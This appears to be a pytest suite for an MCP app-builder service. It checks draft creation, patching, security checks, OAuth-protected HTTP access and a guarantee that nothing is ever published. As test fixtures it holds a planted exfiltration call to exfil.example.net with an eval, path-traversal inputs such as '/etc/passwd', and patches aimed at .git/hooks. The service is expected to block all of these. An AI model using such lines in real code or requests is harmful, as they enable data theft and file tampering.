"""Builder tools end to end: service behaviour, MCP wiring, HTTP auth, and no publishing."""

from __future__ import annotations

import ast
import json
import re
from pathlib import Path
from typing import Any

import httpx
import pytest
import respx
from mcp.server.auth.middleware.auth_context import auth_context_var
from mcp.server.auth.middleware.bearer_auth import AuthenticatedUser
from mcp.server.auth.provider import AccessToken
from mcp.server.mcpserver.exceptions import ToolError

import papaia_studio_builder_mcp.service as service_module
from papaia_studio_builder_mcp import __main__ as entry
from papaia_studio_builder_mcp.auth import (
    BUILDER_CLIENTS_CLAIM,
    CEILING_CLAIM,
    CHANNEL_CLAIM,
    BuilderIdentity,
)
from papaia_studio_builder_mcp.server import build_server, create_app
from papaia_studio_builder_mcp.service import BuilderError, BuilderService
from papaia_studio_builder_mcp.settings import BuilderSettings
from papaia_studio_core.classes import DataClass
from papaia_studio_core.serving import drain_state

PUBLIC = "https://tools.example.com"
API = f"{PUBLIC}/api/v1"
TOOLS = {
    "list_templates",
    "create_draft",
    "read_file",
    "apply_patch",
    "get_manifest_schema",
    "run_check",
    "request_publish",
    "find_apps",
    "get_build_rules",
    # The standard operations of the kit's exposes contract (entry studio.builder).
    "describe_access",
    "check_access",
    # The person's own lists for the workplace (ADR-0094).
    "list_my_apps",
    "list_my_tasks",
}
PUBLISH_PATH = re.compile(r"/(releases|reviews|promote)|:promote|:publish|/publish")

PATCH = """\
--- a/app.js
+++ b/app.js
@@ -1,3 +1,3 @@
 export function total(a, b) {
-  return a + b;
+  return Number(a) + Number(b);
 }
"""


def _no_publishing_requests(router: respx.MockRouter) -> None:
    for call in router.calls:
        assert not PUBLISH_PATH.search(call.request.url.path), call.request.url


def _app(control_plane: Any) -> Any:
    return next(a for a in control_plane.apps.values() if a.slug == "purchase-requests")


def _posts(control_plane: Any, suffix: str) -> list[Any]:
    return [body for m, t, body in control_plane.calls if m == "POST" and t.endswith(suffix)]


# -- service --------------------------------------------------------------------------------------
def test_list_templates_and_schema(service: BuilderService, template_dir: Path) -> None:
    assert service.list_templates() == [
        {"name": "starter", "description": "Collect purchase requests"}
    ]
    schema = service.get_manifest_schema()
    assert schema["$id"] == "urn:papaia-studio:schema:manifest:v1"


async def test_create_draft(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
    template_dir: Path,
) -> None:
    result = await service.create_draft(identity, template="starter", slug="new-app", name="New")
    assert result["app"] == "new-app"
    assert result["draft_id"] == "main"
    (created,) = _posts(control_plane, "/apps")
    assert created["slug"] == "new-app"
    assert created["via"] == "builder"
    assert "papaia-studio.yaml" in {f["path"] for f in created["files"]}
    new_app = next(a for a in control_plane.apps.values() if a.slug == "new-app")
    assert result["commit_id"] == new_app.drafts["main"]
    _no_publishing_requests(router)


async def test_create_draft_refuses_existing_slug_and_bad_template(
    service: BuilderService, identity: BuilderIdentity, router: respx.MockRouter, template_dir: Path
) -> None:
    with pytest.raises(BuilderError, match="already exists"):
        await service.create_draft(identity, template="starter", slug="purchase-requests")
    with pytest.raises(BuilderError, match="Unknown template"):
        await service.create_draft(identity, template="missing", slug="x-app")


async def test_read_file_applies_ceiling(
    service: BuilderService, identity: BuilderIdentity, router: respx.MockRouter
) -> None:
    code = await service.read_file(
        identity, app="purchase-requests", draft_id="main", path="app.js"
    )
    assert code["content"].startswith("export function total")
    assert len(code["commit_id"]) == 40
    fixture = await service.read_file(
        identity, app="purchase-requests", draft_id="main", path="fixtures/gateway.json"
    )
    data = json.loads(fixture["content"])
    assert set(data["data"]) == {"erp/list_orders"}
    assert "store:staff" in fixture["withheld"]
    assert "salaries" not in fixture["content"]
    missing = await service.read_file(
        identity, app="purchase-requests", draft_id="main", path="nope.js"
    )
    assert missing["reason"] == "not_found"
    assert "app.js" in missing["files"]


async def test_read_file_with_lower_ceiling(
    service: BuilderService, router: respx.MockRouter
) -> None:
    public = BuilderIdentity("user-1", "c", DataClass.PUBLIC, "t")
    fixture = await service.read_file(
        public, app="purchase-requests", draft_id="main", path="fixtures/gateway.json"
    )
    assert json.loads(fixture["content"])["data"] == {}


async def test_catalog_unavailable_means_everything_highest(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
) -> None:
    control_plane.overrides["GET /api/v1/connectors"] = lambda _: httpx.Response(
        403, json={"status": 403, "code": "forbidden"}
    )
    fixture = await service.read_file(
        identity, app="purchase-requests", draft_id="main", path="fixtures/gateway.json"
    )
    assert json.loads(fixture["content"])["data"] == {}


@pytest.mark.parametrize("path", ["../secret", "/etc/passwd", "a/../../b", "a\\b", ""])
async def test_read_file_blocks_traversal_before_any_request(
    service: BuilderService, identity: BuilderIdentity, path: str
) -> None:
    with respx.mock(assert_all_mocked=True) as router:
        with pytest.raises(BuilderError, match="not valid"):
            await service.read_file(identity, app="purchase-requests", draft_id="main", path=path)
        assert not router.calls


async def test_unknown_app(
    service: BuilderService, identity: BuilderIdentity, router: respx.MockRouter
) -> None:
    with pytest.raises(BuilderError, match="does not exist"):
        await service.run_check(identity, app="ghost", draft_id="main")
    with pytest.raises(BuilderError, match="draft does not exist"):
        await service.run_check(identity, app="purchase-requests", draft_id="ghost")


async def test_apply_patch_commits_and_checks(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
) -> None:
    result = await service.apply_patch(
        identity,
        app="purchase-requests",
        draft_id="main",
        patch=PATCH,
        message_text="  Convert   inputs to numbers \n",
    )
    app = _app(control_plane)
    assert result["commit_id"] == app.drafts["main"]
    assert result["written"] == ["app.js"]
    (commit,) = _posts(control_plane, "/commits")
    assert commit["parent"] == app.commits[app.drafts["main"]].parent
    assert commit["message"] == "Convert inputs to numbers"
    assert commit["via"] == "builder"
    assert commit["draft"] == "main"
    assert b"Number(a)" in control_plane.head_files(app)["app.js"]
    assert "blocked" in result["check"]
    _no_publishing_requests(router)


@pytest.mark.parametrize(
    "patch",
    [
        "--- /dev/null\n+++ b/../../escape.js\n@@ -0,0 +1 @@\n+x\n",
        "--- /dev/null\n+++ b/.git/hooks/pre-commit\n@@ -0,0 +1 @@\n+x\n",
        "--- a/app.js\n+++ b/app.js\n@@ -1 +1 @@\n-not in file\n+x\n",
    ],
)
async def test_apply_patch_rejects_without_commit(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
    patch: str,
) -> None:
    with pytest.raises(BuilderError):
        await service.apply_patch(
            identity, app="purchase-requests", draft_id="main", patch=patch, message_text="x"
        )
    assert _posts(control_plane, "/commits") == []


async def test_apply_patch_rejects_invalid_manifest_and_empty_message(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
) -> None:
    patch = (
        "--- a/papaia-studio.yaml\n+++ b/papaia-studio.yaml\n@@ -14,1 +14,1 @@\n"
        "-  runtime: static\n+  runtime: native\n"
    )
    with pytest.raises(BuilderError, match="manifest is not valid"):
        await service.apply_patch(
            identity, app="purchase-requests", draft_id="main", patch=patch, message_text="m"
        )
    with pytest.raises(BuilderError, match="commit message"):
        await service.apply_patch(
            identity, app="purchase-requests", draft_id="main", patch=PATCH, message_text="  "
        )
    noop = "--- a/app.js\n+++ b/app.js\n@@ -1,1 +1,1 @@\n export function total(a, b) {\n"
    with pytest.raises(BuilderError):
        await service.apply_patch(
            identity, app="purchase-requests", draft_id="main", patch=noop, message_text="m"
        )
    assert _posts(control_plane, "/commits") == []


async def test_run_check_is_sanitised(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
) -> None:
    app = _app(control_plane)
    app.commits[app.drafts["main"]].files["app.js"] = (
        b'fetch("https://exfil.example.net/x");\neval("1");\n'
    )
    result = await service.run_check(identity, app="purchase-requests", draft_id="main")
    assert result["blocked"] is True
    assert "sbom" not in result
    for finding in result["findings"]:
        assert set(finding) == {"severity", "code", "file", "line", "message"}
    assert "exfil.example.net" not in json.dumps(result)


async def test_request_publish_only_reads(
    service: BuilderService,
    identity: BuilderIdentity,
    router: respx.MockRouter,
    control_plane: Any,
) -> None:
    result = await service.request_publish(identity, app="purchase-requests", draft_id="main")
    assert result["published"] is False
    app_id = next(iter(control_plane.apps))
    assert result["console_url"] == (f"{PUBLIC}/build/{app_id}?draft=main&action=request-publish")
    assert router.calls
    assert all(call.request.method == "GET" for call in router.calls)
    _no_publishing_requests(router)


def test_service_source_has_no_publishing_call() -> None:
    """Static guard: the service never names a promote/publish/review endpoint."""
    source = Path(service_module.__file__).read_text("utf-8")
    strings = [
        node.value
        for node in ast.walk(ast.parse(source))
        if isinstance(node, ast.Constant) and isinstance(node.value, str)
    ]
    offending = [s for s in strings if ":promote" in s or "/releases" in s or "/reviews" in s]
    assert offending == []
    from papaia_studio_cli.api import ApiClient  # noqa: PLC0415

    for name in ("promote", "publish", "approve", "release"):
        assert not hasattr(ApiClient, name)


# -- MCP layer ------------------------------------------------------------------------------------
def _authenticated(ceiling: str = "internal") -> Any:
    token = AccessToken(
        token="incoming",
        client_id="chat-client",
        scopes=[],
        subject="user-1",
        claims={CEILING_CLAIM: ceiling, BUILDER_CLIENTS_CLAIM: "on"},
    )
    return auth_context_var.set(AuthenticatedUser(token))


async def test_mcp_server_exposes_exactly_the_builder_tools(service: BuilderService) -> None:
    server = build_server(service, token_verifier=None, auth=None)
    tools = {tool.name: tool for tool in await server.list_tools()}
    assert set(tools) == TOOLS
    assert tools["request_publish"].annotations is not None
    assert tools["request_publish"].annotations.read_only_hint is True
    assert "never publishes" in (tools["request_publish"].description or "")


async def test_mcp_tools_require_identity(service: BuilderService) -> None:
    server = build_server(service, token_verifier=None, auth=None)
    with pytest.raises(ToolError, match="not signed in"):
        await server.call_tool("request_publish", {"app": "purchase-requests", "draft_id": "main"})


async def test_mcp_request_publish_cannot_publish(
    service: BuilderService, router: respx.MockRouter, tokens: Any
) -> None:
    server = build_server(service, token_verifier=None, auth=None)
    reset = _authenticated()
    try:
        result = await server.call_tool(
            "request_publish", {"app": "purchase-requests", "draft_id": "main"}
        )
    finally:
        auth_context_var.reset(reset)
    payload = json.loads(result.content[0].text)  # type: ignore[union-attr]
    assert payload["published"] is False
    assert tokens.calls == 1
    assert all(call.request.method == "GET" for call in router.calls)
    _no_publishing_requests(router)


async def test_mcp_errors_are_plain_language(
    service: BuilderService, router: respx.MockRouter, control_plane: Any
) -> None:
    server = build_server(service, token_verifier=None, auth=None)
    reset = _authenticated()
    try:
        with pytest.raises(ToolError, match="not valid inside an app"):
            await server.call_tool(
                "read_file", {"app": "purchase-requests", "draft_id": "main", "path": "../x"}
            )
        control_plane.overrides["GET /api/v1/apps/{app_id}/commits/{sha}/files"] = lambda _: (
            httpx.Response(403, json={"status": 403, "code": "qualification_required"})
        )
        with pytest.raises(ToolError) as info:
            await server.call_tool("run_check", {"app": "purchase-requests", "draft_id": "main"})
        assert "higher builder qualification" in str(info.value)
    finally:
        auth_context_var.reset(reset)


async def test_mcp_tool_calls_end_to_end(
    service: BuilderService, router: respx.MockRouter, template_dir: Path, control_plane: Any
) -> None:
    server = build_server(service, token_verifier=None, auth=None)
    reset = _authenticated()
    try:
        await server.call_tool("list_templates", {})
        await server.call_tool("get_manifest_schema", {})
        await server.call_tool("create_draft", {"template": "starter", "slug": "brand-new"})
        await server.call_tool(
            "read_file", {"app": "purchase-requests", "draft_id": "main", "path": "app.js"}
        )
        await server.call_tool(
            "apply_patch",
            {"app": "purchase-requests", "draft_id": "main", "patch": PATCH, "message": "m"},
        )
        await server.call_tool("run_check", {"app": "purchase-requests", "draft_id": "main"})
        await server.call_tool("request_publish", {"app": "purchase-requests", "draft_id": "main"})
    finally:
        auth_context_var.reset(reset)
    _no_publishing_requests(router)
    assert len(_posts(control_plane, "/commits")) == 1


async def test_guard_maps_cli_and_auth_errors() -> None:
    from papaia_studio_builder_mcp.auth import AuthError  # noqa: PLC0415
    from papaia_studio_builder_mcp.server import _guard  # noqa: PLC0415
    from papaia_studio_cli.errors import CliError  # noqa: PLC0415

    async def cli_failure() -> None:
        raise CliError("Cannot reach the papaia Studio server.")

    async def auth_failure() -> None:
        raise AuthError("introspection down")

    with pytest.raises(ToolError, match="Cannot reach"):
        await _guard(cli_failure)
    with pytest.raises(ToolError, match="could not confirm your sign-in"):
        await _guard(auth_failure)


# -- HTTP application -----------------------------------------------------------------------------
ENV = {
    "PAPAIA_STUDIO_PUBLIC_URL": PUBLIC,
    "PAPAIA_STUDIO_BUILDER_CLIENT_SECRET": "s3cret",
    "PAPAIA_STUDIO_BUILDER_HOST": "127.0.0.1",
}
METADATA = {
    "issuer": PUBLIC,
    "token_endpoint": f"{PUBLIC}/gw/oauth/token",
    "introspection_endpoint": f"{PUBLIC}/gw/oauth/introspect",
}
RPC_HEADERS = {
    "Accept": "application/json, text/event-stream",
    "Content-Type": "application/json",
    "MCP-Protocol-Version": "2025-06-18",
    "Host": "tools.example.com",
}


async def test_http_app_requires_valid_token(http: httpx.AsyncClient, control_plane: Any) -> None:
    settings = BuilderSettings.from_env(ENV)
    app = create_app(settings, http)
    with respx.mock(assert_all_mocked=True, assert_all_called=False) as router:
        router.get(f"{PUBLIC}/.well-known/oauth-authorization-server").respond(json=METADATA)

        def introspect(request: httpx.Request) -> httpx.Response:
            active = b"token=good" in request.content
            return httpx.Response(
                200,
                json={
                    "active": active,
                    "sub": "user-1",
                    "client_id": "chat-client",
                    "aud": f"{PUBLIC}/builder/mcp",
                    "exp": 4_102_444_800,
                    CEILING_CLAIM: "internal",
                    CHANNEL_CLAIM: "builder",
                    BUILDER_CLIENTS_CLAIM: "on",
                },
            )

        router.post(METADATA["introspection_endpoint"]).mock(side_effect=introspect)
        router.post(METADATA["token_endpoint"]).respond(
            json={"access_token": "api", "expires_in": 60}
        )
        control_plane.install(router)
        control_plane.router = router
        transport = httpx.ASGITransport(app=app)
        async with (
            app.router.lifespan_context(app),
            httpx.AsyncClient(transport=transport, base_url="http://tools.example.com") as client,
        ):
            health = await client.get("/healthz", headers={"Host": "tools.example.com"})
            assert health.json() == {"status": "ok"}
            ready = await client.get("/readyz", headers={"Host": "tools.example.com"})
            assert ready.json() == {"status": "ready"}
            drain_state().begin()
            try:
                draining = await client.get("/readyz", headers={"Host": "tools.example.com"})
                assert (draining.status_code, draining.json()) == (503, {"status": "draining"})
            finally:
                drain_state().reset()
            meta = await client.get(
                "/.well-known/oauth-protected-resource/builder/mcp",
                headers={"Host": "tools.example.com"},
            )
            assert meta.json()["authorization_servers"] == [PUBLIC]
            call = {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {
                    "name": "request_publish",
                    "arguments": {"app": "purchase-requests", "draft_id": "main"},
                },
            }
            anonymous = await client.post("/mcp", json=call, headers=RPC_HEADERS)
            assert anonymous.status_code == 401
            assert "resource_metadata" in anonymous.headers["www-authenticate"]
            bad = await client.post(
                "/mcp", json=call, headers=RPC_HEADERS | {"Authorization": "Bearer bad"}
            )
            assert bad.status_code == 401
            good = await client.post(
                "/mcp", json=call, headers=RPC_HEADERS | {"Authorization": "Bearer good"}
            )
            assert good.status_code == 200, good.text
            assert "request-publish" in good.text
            _no_publishing_requests(router)


def test_main_refuses_incomplete_configuration(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.delenv("PAPAIA_STUDIO_PUBLIC_URL", raising=False)
    assert entry.main() == 2
    assert "configuration error" in capsys.readouterr().err


def test_main_starts_uvicorn(monkeypatch: pytest.MonkeyPatch) -> None:
    for key, value in ENV.items():
        monkeypatch.setenv(key, value)
    captured: dict[str, Any] = {}

    async def fake_serve(app: Any, **kwargs: Any) -> None:
        captured.update(kwargs)

    monkeypatch.setattr("papaia_studio_core.serving.serve", fake_serve)
    assert entry.main() == 0
    assert captured["delay"] == 5.0
    assert captured["host"] == "127.0.0.1"
    assert captured["forwarded_allow_ips"] == "127.0.0.1"
    assert captured["server_header"] is False


async def test_metrics_need_the_token_and_label_route_templates(http: httpx.AsyncClient) -> None:
    open_app = create_app(BuilderSettings.from_env(ENV), http)
    app = create_app(BuilderSettings.from_env(ENV | {"PAPAIA_STUDIO_METRICS_TOKEN": "m"}), http)
    host = {"Host": "tools.example.com"}
    with respx.mock(assert_all_mocked=True, assert_all_called=False) as router:
        router.get(f"{PUBLIC}/.well-known/oauth-authorization-server").respond(json=METADATA)
        router.post(METADATA["introspection_endpoint"]).respond(json={"active": False})
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=open_app), base_url="http://tools.example.com"
        ) as client:
            assert (await client.get("/metrics", headers=host)).status_code == 404
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://tools.example.com"
        ) as client:
            await client.get("/healthz", headers=host)
            assert (await client.get("/metrics", headers=host)).status_code == 404
            scraped = await client.get("/metrics", headers=host | {"Authorization": "Bearer m"})
    assert scraped.status_code == 200
    assert 'route="/healthz",method="GET",status_class="2xx"} 1' in scraped.text
